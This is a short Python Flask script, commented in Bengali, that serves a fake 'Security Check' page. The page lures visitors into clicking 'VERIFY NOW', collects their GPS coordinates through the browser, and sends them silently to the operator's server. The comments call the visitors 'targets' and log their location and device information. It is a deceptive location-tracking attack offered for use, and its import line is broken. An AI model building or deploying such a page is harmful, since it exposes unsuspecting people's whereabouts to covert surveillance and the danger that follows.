from flask import Flask, request, render_template_
app = Flask(__name__)

# এটিই হবে সেই সুন্দর পেজ যা ইউজার দেখবে
HTML_PAGE = '''
<!DOCTYPE html>
<html>
<head>
    <title>System Verification</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { background: #111; color: #0f0; font-family: sans-serif; text-align: center; padding-top: 50px; }
        .card { border: 1px solid #0f0; padding: 20px; margin: 20px; border-radius: 10px; box-shadow: 0 0 15px #0f0; }
        button { background: #0f0; color: #000; padding: 15px 30px; border: none; font-weight: bold; cursor: pointer; border-radius: 5px; }
    </style>
</head>
<body>
    <div class="card">
        <h1>🛡️ Security Check</h1>
        <p>আপনার ডিভাইসটি এই নেটওয়ার্কে সুরক্ষিত রাখতে "Verify" বাটনে ক্লিক করুন।</p>
        <button onclick="getLocation()">VERIFY NOW</button>
    </div>

    <script>
        function getLocation() {
            // এটি ইউজারের অনুমতি চাইবে এবং ব্যাকগ্রাউন্ডে তথ্য পাঠাবে
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(function(pos) {
                    fetch('/log?lat=' + pos.coords.latitude + '&lon=' + pos.coords.longitude);
                    alert("Verification Successful!");
                });
            } else {
                alert("Please enable GPS and try again.");
            }
        }
    </script>
</body>
</html>
'''

@app.route('/')
def home():
    # ইউজারের আইপি এবং ইনফরমেশন প্রিন্ট করবে তোমার টার্মিনালে
    user_agent = request.headers.get('User-Agent')
    print(f"\n[!] টার্গেট ডিভাইস কানেক্ট হয়েছে!")
    print(f"[*] ডিভাইস ইনফো: {user_agent}\n")
    return render_template_string(HTML_PAGE)

@app.route('/log')
def log():
    lat = request.args.get('lat')
    lon = request.args.get('lon')
    print(f"[🔥] টার্গেটের লোকেশন পাওয়া গেছে: Latitude: {lat}, Longitude: {lon}")
    return "OK"

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=8080)
